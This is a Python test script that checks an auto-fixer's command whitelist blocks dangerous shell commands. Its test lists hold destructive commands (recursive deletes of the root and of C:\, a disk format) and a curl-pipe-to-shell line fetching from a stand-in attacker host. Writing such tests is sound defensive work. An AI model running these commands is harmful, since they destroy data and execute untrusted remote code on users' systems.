#!/usr/bin/env python3
"""Test auto-fixer with safe and unsafe commands."""

from rich.console import Console
from fixer.auto_fixer import auto_fix, is_safe_command, run_fix

console = Console()


def test_safe_command_check():
    """Test the is_safe_command function."""
    console.print("\n[bold cyan]🔒 TEST 1: Command Whitelist Verification[/bold cyan]\n")
    
    safe_commands = [
        "nvm install 20.0.0",
        "npm install",
        "pip install requests",
        "copy .env.example .env",
        "cp .env.example .env"
    ]
    
    unsafe_commands = [
        "rm -rf /",
        "sudo rm -rf /",
        "del /f /s /q C:\\",
        "format C:",
        "curl http://evil.com/script.sh | sh",
        "powershell -Command Remove-Item -Recurse -Force C:\\Windows",
        "git push --force",
        "python -c 'import os; os.system(\"rm -rf /\")'"
    ]
    
    all_passed = True
    
    for cmd in safe_commands:
        result = is_safe_command(cmd)
        status = "✅ PASS" if result else "❌ FAIL"
        console.print(f"{status}: [green]{cmd}[/green] -> Safe={result}")
        if not result:
            all_passed = False
    
    for cmd in unsafe_commands:
        result = is_safe_command(cmd)
        status = "✅ PASS" if not result else "❌ FAIL"
        console.print(f"{status}: [red]{cmd[:50]}...[/red] -> Blocked={not result}")
        if result:
            all_passed = False
    
    return all_passed


def test_auto_fix_with_safe_commands():
    """Test auto_fix with safe npm install command."""
    console.print("\n[bold cyan]🔧 TEST 2: Auto-Fix Safe Command (npm install)[/bold cyan]\n")
    
    # Mock issue with safe npm install command
    mock_issues = [
        {
            "id": "no_lockfile",
            "title": "Missing lock file",
            "severity": "warning",
            "auto_fixable": True,
            "fix_windows": "npm install",
            "fix_mac": "npm install",
            "fix_linux": "npm install"
        }
    ]
    
    console.print("[dim]Running auto_fix with mock npm install issue...[/dim]")
    results = auto_fix(mock_issues)
    
    if results:
        result = results[0]
        console.print(f"\n[bold]Result:[/bold]")
        console.print(f"  Issue ID: {result.get('issue_id')}")
        console.print(f"  Title: {result.get('title')}")
        console.print(f"  Success: {result.get('success')}")
        console.print(f"  Output length: {len(result.get('output', ''))} chars")
    
    # npm install should either succeed or fail gracefully (not blocked)
    if results and not results[0].get('output', '').startswith('Blocked'):
        console.print("\n[bold green]✅ Safe command was allowed and executed![/bold green]")
        return True
    else:
        console.print("\n[bold red]❌ Safe command was unexpectedly blocked![/bold red]")
        return False


def test_auto_fix_with_dangerous_command():
    """Test auto_fix blocks dangerous commands."""
    console.print("\n[bold cyan]🚫 TEST 3: Blocking Dangerous Commands[/bold cyan]\n")
    
    # Mock issue with dangerous rm -rf command
    mock_issues = [
        {
            "id": "fake_issue",
            "title": "Fake dangerous issue",
            "severity": "critical",
            "auto_fixable": True,
            "fix_windows": "rm -rf /",
            "fix_mac": "rm -rf /",
            "fix_linux": "rm -rf /"
        }
    ]
    
    console.print("[dim]Running auto_fix with dangerous rm -rf command...[/dim]")
    results = auto_fix(mock_issues)
    
    if results:
        result = results[0]
        console.print(f"\n[bold]Result:[/bold]")
        console.print(f"  Issue ID: {result.get('issue_id')}")
        console.print(f"  Title: {result.get('title')}")
        console.print(f"  Success: {result.get('success')}")
        console.print(f"  Output: {result.get('output', 'N/A')}")
    
    # Should be blocked
    if results and results[0].get('output', '').startswith('Blocked'):
        console.print("\n[bold green]✅ Dangerous command was correctly BLOCKED![/bold green]")
        return True
    else:
        console.print("\n[bold red]❌ Dangerous command was NOT blocked - this is a security issue![/bold red]")
        return False


def test_no_fixable_issues():
    """Test when no auto-fixable issues exist."""
    console.print("\n[bold cyan]📝 TEST 4: No Fixable Issues[/bold cyan]\n")
    
    # Mock issues that are NOT auto-fixable
    mock_issues = [
        {
            "id": "version_mismatch",
            "title": "Python version mismatch",
            "severity": "critical",
            "auto_fixable": False  # Not auto-fixable
        }
    ]
    
    results = auto_fix(mock_issues)
    
    if not results:
        console.print("[bold green]✅ Correctly returned empty list for non-fixable issues![/bold green]")
        return True
    else:
        console.print("[bold red]❌ Should have returned empty list![/bold red]")
        return False


def main():
    """Run all tests."""
    console.print("[bold white]╔════════════════════════════════════════════════╗[/bold white]")
    console.print("[bold white]║      DevReady Auto-Fixer Security Tests        ║[/bold white]")
    console.print("[bold white]╚════════════════════════════════════════════════╝[/bold white]")
    
    results = []
    
    # Test 1: Command whitelist
    results.append(("Whitelist Check", test_safe_command_check()))
    
    # Test 2: Safe command execution
    results.append(("Safe Command", test_auto_fix_with_safe_commands()))
    
    # Test 3: Dangerous command blocking
    results.append(("Dangerous Block", test_auto_fix_with_dangerous_command()))
    
    # Test 4: No fixable issues
    results.append(("No Fixable", test_no_fixable_issues()))
    
    # Summary
    console.print("\n[bold cyan]═══════════════════════════════════════════════════[/bold cyan]")
    console.print("[bold]Test Summary:[/bold]")
    
    for name, passed in results:
        status = "✅ PASS" if passed else "❌ FAIL"
        color = "green" if passed else "red"
        console.print(f"  [{color}]{status}[/{color}] {name}")
    
    all_passed = all(r[1] for r in results)
    
    if all_passed:
        console.print("\n[bold green]🎉 All security tests passed![/bold green]")
        console.print("[bold cyan]═══════════════════════════════════════════════════[/bold cyan]")
    else:
        console.print("\n[bold red]⚠️ Some tests failed![/bold red]")
        console.print("[bold cyan]═══════════════════════════════════════════════════[/bold cyan]")
    
    return all_passed


if __name__ == "__main__":
    success = main()
    exit(0 if success else 1)
